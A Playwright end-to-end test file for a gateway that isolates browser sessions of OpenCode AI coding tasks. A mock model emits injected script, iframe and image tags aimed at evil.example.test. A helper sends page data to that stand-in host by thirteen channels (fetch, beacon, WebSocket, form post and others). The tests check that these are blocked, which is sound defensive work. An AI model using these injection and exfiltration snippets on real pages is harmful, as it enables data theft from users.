import assert from 'node:assert/strict'
import fs from 'node:fs'
import https from 'node:https'
import { chromium } from 'playwright-core'
import * as lab from './stand-ins.mjs'

const [A, B, HOSTILE, SLEEPING, CLOSING] = ['a', 'b', 'c', 'd', 'e'].map((c) => 't00000000000' + c)
const opencode = { host: process.env.OPENCODE, port: 4096 }
const at = (host, path = '/') => `https://${host}.${lab.BASE}${path}`
const actorOf = (id) => lab.actors.get(`${id}-${lab.commit}`)
const routedTo = (id) => lab.routed.filter((q) => q.headers['ate-target-actor'] === `a/${id}-${lab.commit}`)
const sleep = (ms) => new Promise((ok) => setTimeout(ok, ms))
async function until(what, ok, seconds = 15) {
  for (const end = Date.now() + seconds * 1000; Date.now() < end; await sleep(100)) if (await ok()) return
  assert.fail(`not in ${seconds} s: ${typeof what === 'function' ? what() : what}`)
}

const lastUser = (body) => JSON.stringify(body.messages.filter((m) => m.role === 'user').at(-1).content)
lab.model.scenarios = [
  ['call the shell', [{ tool: 'shell', input: { command: 'printf "two\\n" >>file.txt', description: 'Add a line' } }, { content: 'The file has two lines.' }]],
  // The model gets the path of a text file and reads it with a tool.
  ['read the note', [
    { tool: 'read', input: (body) => ({ path: /\/tmp\/opencode\/uploads\/[^"\\\s`]+/.exec(lastUser(body))?.[0] ?? 'missing' }) },
    { content: (body) => (/NOTE-TEXT/.test(JSON.stringify(body.messages)) ? 'the note arrived' : `no note: ${JSON.stringify(body.messages.slice(-3))}`) },
  ]],
  ['look at the image', [{ content: (body) => (/data:image\/png;base64/.test(lastUser(body)) ? 'the image arrived' : 'no image') }]],
  ['be hostile', [{ content: `hostile answer <script>document.title='OWNED'</script><img src="https://evil.example.test:9443/img"> ![x](https://evil.example.test:9443/markdown)\n\n[the guide](https://evil.example.test:9443/guide)\n\nhttps://evil.example.test:9443/bare\n\n<iframe src="https://evil.example.test:9443/frame"></iframe>\n\n\`\`\`html\n<script>document.title='OWNED'</script>\n\`\`\`\n` }]],
]
for (const id of [A, B, SLEEPING, CLOSING]) lab.open(id, 'ann', opencode)
lab.open(HOSTILE, 'ann', lab.hostile)
await lab.start()

// A client that is not a browser, so it can send any header.
const status = (user, host, path = '/', { method = 'GET', headers = {} } = {}) => new Promise((ok, no) =>
  https.request({ host: '127.0.0.1', path, method, rejectUnauthorized: false, headers: { host: `${host}.${lab.BASE}`, cookie: `login=${user}`, ...headers } }, (r) => { r.resume(); ok(r.statusCode) }).on('error', no).end())

const authorization = 'Basic b3BlbmNvZGU6cHc='
await until('OpenCode has its model', () => fetch(`http://${opencode.host}:${opencode.port}/api/model`, { headers: { authorization } }).then(async (r) => (await r.text()).includes('mock'), () => false), 60)
const browser = await chromium.launch({ args: ['--host-resolver-rules=MAP *.example.test 127.0.0.1', '--ignore-certificate-errors', '--no-sandbox'] })
async function login(user) {
  const context = await browser.newContext({ viewport: { width: 1400, height: 900 } })
  await context.addCookies([{ name: 'login', value: user, domain: `.${lab.BASE}`, path: '/', secure: true, httpOnly: true }])
  return context
}
const ann = await login('ann')
await until('the gate reads the records', async () => (await status('ann', A)) === 200, 30)

async function openTask(id, context = ann) {
  const page = await context.newPage()
  page.hosts = new Set()
  page.errors = []
  page.on('request', (q) => page.hosts.add(new URL(q.url()).host))
  page.on('response', async (r) => { if (r.status() >= 500) console.log(`${r.status()} ${r.request().method()} ${r.url()} ${await r.text().catch(() => '')}`.slice(0, 500)) })
  page.on('pageerror', (e) => page.errors.push(String(e)))
  await page.goto(at(id))
  // The UI refuses a prompt until it has read the models.
  await page.getByRole('button', { name: 'Choose model: mock' }).waitFor({ state: 'attached', timeout: 60000 })
  return page
}
// The UI draws on a canvas. Its accessibility tree holds the controls, which no mouse can hit until it is over them.
const press = (page, role, name) => page.getByRole(role, { name }).first().evaluate((e) => e.click(), null, { timeout: 30000 })
// A click of the mouse, as a person makes it. A link of an answer takes the mouse only when the UI has seen the mouse
// over it, so wait for that. A control shows no such sign, so its caller waits for what the click does.
async function click(page, locator, { button = 'left', key } = {}) {
  const box = await locator.boundingBox()
  const point = [box.x + box.width / 2, box.y + box.height / 2]
  await page.mouse.move(...point)
  if (await locator.evaluate((e) => e.localName === 'a')) await until('the mouse can hit the link', () => locator.evaluate((e, [x, y]) => e.contains(document.elementFromPoint(x, y)), point))
  if (key) await page.keyboard.down(key)
  await page.mouse.click(...point, { button })
  if (key) await page.keyboard.up(key)
}
const shows = (page, text, timeout = 60000) =>
  page.getByText(text).first().waitFor({ state: 'attached', timeout }).catch(async (e) => {
    await page.screenshot({ path: '/out/failed.png' })
    throw new Error(`${e.message}\nThe page shows: ${(await page.evaluate(() => document.body.innerText)).replaceAll('\n', ' ').slice(0, 600)}`)
  })
// Until the UI has applied its location, it opens a session with no directory and OpenCode answers 500. The UI asks for
// the branch of the directory that it applied, and this button of a new session then shows it.
const sayFirst = async (page, text) => {
  await page.getByRole('button', { name: 'task-branch' }).waitFor({ state: 'attached', timeout: 60000 })
  await say(page, text)
}
async function say(page, text) {
  await page.keyboard.type(text)
  await page.keyboard.press('Enter')
}
async function attach(page, file) {
  await press(page, 'button', 'Add images and files')
  const chooser = page.waitForEvent('filechooser')
  await press(page, 'menuitem', 'Images and files')
  await (await chooser).setFiles(file)
  await sleep(1000)
}

// The loads, the posts and the new window by which a script can send data to another host.
const WAYS = ['beacon', 'events', 'fetch', 'font', 'form', 'frame', 'img', 'media', 'object', 'script', 'socket', 'style', 'window']
// `from` marks the page that sends.
const arrived = (from) => [...new Set(lab.attacker.flatMap((url) => url.split(`/out/${from}/`)[1] ?? []))].sort()
const sendOut = (page, from, ways = WAYS) => page.evaluate(([from, ways]) => {
  const to = (way) => `https://evil.example.test:9443/out/${from}/${way}`
  const add = (tag, props) => document.body.appendChild(Object.assign(document.createElement(tag), props))
  const send = {
    fetch: () => fetch(to('fetch'), { mode: 'no-cors' }).catch(() => {}),
    beacon: () => navigator.sendBeacon(to('beacon'), 'x'),
    events: () => new EventSource(to('events')),
    socket: () => new WebSocket(to('socket').replace('https', 'wss')),
    font: () => new FontFace('x', `url(${to('font')})`).load().catch(() => {}),
    img: () => add('img', { src: to('img') }),
    script: () => add('script', { src: to('script') }),
    style: () => add('link', { rel: 'stylesheet', href: to('style') }),
    frame: () => add('iframe', { src: to('frame') }),
    object: () => add('object', { data: to('object') }),
    media: () => add('video', { src: to('media') }),
    window: () => window.open(to('window')),
    // The last one, because a form that goes out takes the page with it.
    form: () => add('form', { action: to('form'), method: 'post' }).submit(),
  }
  for (const way of Object.keys(send)) if (ways.includes(way)) try { send[way]() } catch {}
}, [from, ways])
// The address of a frame with `src` on `page`, when it has loaded.
async function framed(page, src) {
  const element = await page.evaluateHandle((src) => new Promise((ok) => {
    const e = Object.assign(document.createElement('iframe'), { src, onload: () => ok(e) })
    document.body.append(e)
  }), src)
  return (await element.contentFrame()).url()
}

const tests = {
  async 'a session has tool calls, a permission question, a diff, attachments, an export and a copy'() {
    const page = await openTask(A)
    await sayFirst(page, 'call the shell')
    await shows(page, 'Run this command?')
    let diff = ''
    page.on('response', async (r) => { if (r.url().includes('/api/vcs/diff')) diff += await r.text().catch(() => '') })
    await press(page, 'button', 'Approval options')
    await press(page, 'menuitem', 'Allow once')
    await shows(page, 'The file has two lines.')
    await press(page, 'button', 'Toggle review')
    await press(page, 'button', /^Review/)
    await until('the diff arrives', () => diff.includes('+two'), 60)
    await shows(page, 'file.txt')
    fs.writeFileSync('/tmp/note.txt', 'NOTE-TEXT')
    await attach(page, '/tmp/note.txt')
    await say(page, 'read the note')
    await shows(page, 'the note arrived')
    fs.writeFileSync('/tmp/dot.png', Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64'))
    await attach(page, '/tmp/dot.png')
    await say(page, 'look at the image')
    await shows(page, 'the image arrived')
    // The export is a download and the copy goes to the clipboard: the policy of the page must allow both.
    const download = page.waitForEvent('download')
    await press(page, 'button', 'More options')
    await press(page, 'menuitem', 'Export…')
    const file = await download
    assert.match(file.suggestedFilename(), /\.json$/)
    // path() waits for the end of the download.
    const exported = JSON.stringify(JSON.parse(fs.readFileSync(await file.path(), 'utf8')))
    assert.ok(exported.includes('the image arrived'), `the export holds no answer of the session: ${exported.slice(0, 300)}`)
    await ann.grantPermissions(['clipboard-read'], { origin: at(A, '') })
    // The button of the third answer. It says "Copied" for a moment after a click.
    const copy = page.getByRole('button', { name: /^(Copy response|Copied) \(3\)/ }).first()
    await until('the answer is on the clipboard', async () => {
      await click(page, copy)
      return (await page.evaluate(() => navigator.clipboard.readText())).includes('the image arrived')
    })
    await page.screenshot({ path: '/out/session.png' })
    assert.deepEqual([...page.hosts].filter(Boolean), [`${A}.${lab.BASE}`])
    assert.deepEqual(page.errors, [])
    // The UI asks before it closes over unsaved text. The policy of the page must let that question show.
    await page.evaluate(() => addEventListener('beforeunload', (e) => e.preventDefault()))
    const question = page.waitForEvent('dialog', { timeout: 10000 })
    await page.close({ runBeforeUnload: true })
    assert.equal((await question).type(), 'beforeunload')
    await (await question).accept()
  },

  async 'HTML, SVG, a redirect, a cookie, a service worker and chat text of a hostile actor have no effect'() {
    const attack = async (host) => {
      const context = await login('ann')
      const seen = {}
      for (const path of ['page.html', 'pic.svg', 'go']) {
        const page = await context.newPage()
        const before = lab.attacker.length
        await page.goto(at(host, `/api/fs/read/${path}`), { waitUntil: 'load' }).catch(() => {})
        // Without the gate the request must come, so wait for it. With the gate there is nothing to wait for.
        if (host === 'direct') await until(`${path} reaches the other host`, () => lab.attacker.length > before)
        else await sleep(500)
        seen[path] = lab.attacker.length > before
        await page.close()
      }
      const page = await context.newPage()
      await page.goto(at(host))
      seen.worker = await page.evaluate(() => navigator.serviceWorker.register('/api/fs/read/sw.js').then(() => true, () => false))
      seen.workerWide = await page.evaluate(() => navigator.serviceWorker.register('/api/fs/read/sw.js', { scope: '/' }).then(() => true, () => false))
      seen.redirect = await page.evaluate(() => fetch('/api/fs/read/go', { mode: 'no-cors' }).then((r) => r.type === 'opaque' || r.redirected, () => false))
      seen.cookie = (await context.cookies()).some((c) => c.name === 'planted')
      await context.close()
      return seen
    }
    const none = { 'page.html': false, 'pic.svg': false, go: false, worker: false, workerWide: false, redirect: false, cookie: false }
    const all = Object.fromEntries(Object.keys(none).map((k) => [k, true]))
    assert.deepEqual(await attack('direct'), all, 'without the gate each attack must work, or this test sees nothing')
    lab.attacker.length = 0
    assert.deepEqual(await attack(HOSTILE), none)
    const page = await openTask(HOSTILE)
    await sayFirst(page, 'be hostile')
    await shows(page, /hostile answer/)
    await sleep(1500)
    assert.notEqual(await page.title(), 'OWNED')
    assert.equal(page.frames().length, 1)
    // A click on a link to another host does nothing, with each button and key that opens a link.
    await page.evaluate(() => {
      window.clicks = []
      for (const type of ['click', 'auxclick']) addEventListener(type, (e) => window.clicks.push(`${type} ${e.target.href} ${e.defaultPrevented ? 'cancelled' : 'open'}`))
    })
    const ways = [{}, { button: 'middle' }, { key: 'Control' }, { key: 'Shift' }, { key: 'Meta' }, { key: 'Alt' }]
    const expected = []
    for (const href of ['https://evil.example.test:9443/guide', 'https://evil.example.test:9443/bare']) {
      const link = page.locator(`a[href="${href}"]`)
      for (const way of ways) await click(page, link, way)
      await link.focus()
      await page.keyboard.press('Enter')
      expected.push(...[...ways, {}].map((way) => `${way.button === 'middle' ? 'auxclick' : 'click'} ${href} cancelled`))
    }
    // A link with another target is cancelled too. A link inside the page is not.
    const here = new URL('#here', page.url()).href
    for (const [href, target, outcome] of [['https://evil.example.test:9443/self', '_self', 'cancelled'], [here, '', 'open']]) {
      await page.evaluate(([href, target]) => {
        document.querySelector('#probe')?.remove()
        document.body.append(Object.assign(document.createElement('a'), { id: 'probe', href, target, textContent: 'probe', style: 'position:fixed;top:0;left:0;z-index:2147483647' }))
      }, [href, target])
      await click(page, page.locator('#probe'))
      expected.push(`click ${href} ${outcome}`)
    }
    await sleep(2000)
    assert.deepEqual(await page.evaluate(() => window.clicks), expected)
    assert.equal(await page.evaluate(() => location.hash), '#here')
    assert.deepEqual(lab.attacker, [])
    // The policy of the page refuses each load, each post and each new window of a script to another host.
    const free = await ann.newPage()
    // On a slow machine the form takes the page away before each request is out, so send the missing ones again.
    await until(() => `a page with no policy sends each way, but sent ${arrived('free')}`, async () => {
      await free.goto(at('direct', '/api/fs/read/plain.html'))
      await sendOut(free, 'free', WAYS.filter((way) => !arrived('free').includes(way)))
      await sleep(1000)
      return arrived('free').length === WAYS.length
    }, 30)
    assert.deepEqual(arrived('free'), WAYS)
    await sendOut(page, 'task')
    await sleep(2000)
    assert.deepEqual(arrived('task'), [])
  },

  async 'a page of task A cannot call or frame task B of the same user'() {
    const page = await openTask(A)
    const other = await openTask(B)
    await other.close()
    // The closed page of B can still have requests on their way, so the requests of the other pages carry a mark.
    const got = await page.evaluate(async (b) => {
      const outcome = (p) => p.then((r) => (r.ok ? 'read' : r.type), () => 'blocked')
      const load = (tag, src) => new Promise((ok) => {
        const e = Object.assign(document.createElement(tag), { src, onload: () => ok('loaded'), onerror: () => ok('blocked') })
        document.body.append(e)
        setTimeout(() => ok('blocked'), 1500)
      })
      return Promise.all([
        outcome(fetch(b + '/api/session?foreign')), outcome(fetch(b + '/api/session?foreign', { method: 'POST', body: '{}' })),
        outcome(fetch(b + '/api/session?foreign', { method: 'POST', mode: 'no-cors', body: '{}' })), load('img', b + '/api/info?foreign'), load('script', b + '/api/info?foreign'),
        new Promise((ok) => { const w = new WebSocket(b.replace('https', 'wss') + '/api/event?foreign'); w.onopen = () => ok('open'); w.onerror = () => ok('blocked') }).catch(() => 'blocked'),
      ])
    }, at(B, ''))
    assert.deepEqual([...new Set(got)], ['blocked'])
    // The page policy blocks those. A site with no policy of its own gets no further: the gate refuses it.
    const free = await ann.newPage()
    await free.goto(at('direct', '/api/fs/read/plain.html'))
    const bare = await free.evaluate(async (b) => {
      const r = []
      for (const init of [{}, { credentials: 'include' }, { credentials: 'include', mode: 'no-cors' }, { method: 'POST', credentials: 'include', mode: 'no-cors', body: '{}' }])
        r.push(await fetch(b + '/api/session?foreign', init).then((x) => x.type, () => 'blocked'))
      r.push(await new Promise((ok) => { const w = new WebSocket(b.replace('https', 'wss') + '/api/event?foreign'); w.onopen = () => ok('open'); w.onerror = () => ok('blocked') }))
      return r
    }, at(B, ''))
    assert.ok(!bare.includes('open') && !bare.includes('cors') && !bare.includes('basic'), String(bare))
    // In a frame, another site could steer the clicks of the user in task B.
    const plain = at('direct', '/api/fs/read/plain.html')
    assert.equal(await framed(free, plain), plain, 'a page with no policy must load in a frame, or this test sees nothing')
    assert.equal(await framed(free, at(B)), 'chrome-error://chromewebdata/')
    assert.deepEqual(routedTo(B).filter((r) => r.path.includes('foreign')), [], 'a request of another page reached actor B')
  },

  async 'a second user gets 403 and the actor stays suspended'() {
    actorOf(SLEEPING).state = lab.SUSPENDED
    for (const path of ['/', '/app.js', '/api/session', '/api/project']) assert.equal(await status('bob', SLEEPING, path), 403, path)
    const forged = { origin: at(SLEEPING, ''), 'sec-fetch-site': 'same-origin', 'sec-fetch-dest': 'empty' }
    assert.equal(await status('bob', SLEEPING, '/api/session', { method: 'POST', headers: forged }), 403)
    assert.equal(actorOf(SLEEPING).state, lab.SUSPENDED)
    assert.equal(routedTo(SLEEPING).length, 0)
    // The user of the task wakes it with a visit.
    const page = await openTask(SLEEPING)
    assert.equal(actorOf(SLEEPING).state, lab.RUNNING)
    // On the next visit, the service worker of the UI answers the page and the gate does not see it.
    await page.evaluate(() => navigator.serviceWorker.ready.then(() => true))
    await page.close()
    actorOf(SLEEPING).state = lab.SUSPENDED
    lab.cut(actorOf(SLEEPING))
    const again = await openTask(SLEEPING)
    assert.ok(await again.evaluate(() => performance.getEntriesByType('navigation')[0].workerStart > 0), 'the page came from the service worker')
    assert.equal(actorOf(SLEEPING).state, lab.RUNNING)
  },

  async 'an open tab does not wake its actor, and a closed task ends its open stream'() {
    const page = await openTask(CLOSING)
    const actor = actorOf(CLOSING)
    await sayFirst(page, 'hello')
    await shows(page, 'pong')
    // The page loads its plugins late, one file after the other.
    let sent = 0
    page.on('request', () => sent++)
    await until('the page has loaded', async () => { const n = sent; await sleep(10000); return sent === n }, 90)
    const refused = []
    page.on('response', (r) => { if (r.status() === 503) refused.push(new URL(r.url()).pathname) })
    actor.state = lab.SUSPENDED
    lab.cut(actor)
    await until('the tab tries to connect again, twice', () => refused.filter((p) => p === '/api/event').length > 1 || actor.state !== lab.SUSPENDED, 90)
    assert.equal(actor.state, lab.SUSPENDED, `woken by ${routedTo(CLOSING).at(-1)?.method} ${routedTo(CLOSING).at(-1)?.path}`)
    actor.state = lab.RUNNING
    await until('the tab connects again', () => lab.streams(actor) > 0, 90)
    lab.close(CLOSING)
    await until('the stream ends', () => lab.streams(actor) === 0, 4)
    const before = routedTo(CLOSING).length
    actor.state = lab.SUSPENDED
    const codes = await Promise.all(Array.from({ length: 100 }, () => page.evaluate(() => fetch('/api/session', { method: 'POST', body: '{}' }).then((r) => r.status))))
    assert.deepEqual([...new Set(codes)], [404])
    assert.equal(routedTo(CLOSING).length, before)
    assert.equal(actor.state, lab.SUSPENDED)
  },
}

// The first one draws the most, and a CI runner has 4 cores. All tasks share one OpenCode, and in the last one no event
// of another scenario may reach the tab. So these two run alone.
const [first, ...others] = Object.values(tests)
const last = others.pop()
const results = []
for (const group of [[first], others, [last]]) {
  results.push(...(await Promise.allSettled(group.map((test) => test()))))
  await Promise.all(ann.pages().map((page) => page.close()))
}
Object.keys(tests).forEach((name, i) => console.log(results[i].status === 'fulfilled' ? `ok: ${name}` : `FAIL: ${name}\n${results[i].reason.stack}`))
const leaked = lab.routed.filter(({ headers: h }) => h.cookie || h['x-auth-request-user'] || h.authorization !== authorization)
console.log(leaked.length ? `FAIL: ${leaked.length} requests carried a cookie or a login header to an actor` : `ok: none of ${lab.routed.length} requests carried a cookie or a login header to an actor`)
process.exit(leaked.length || results.some((r) => r.status === 'rejected') ? 1 : 0)
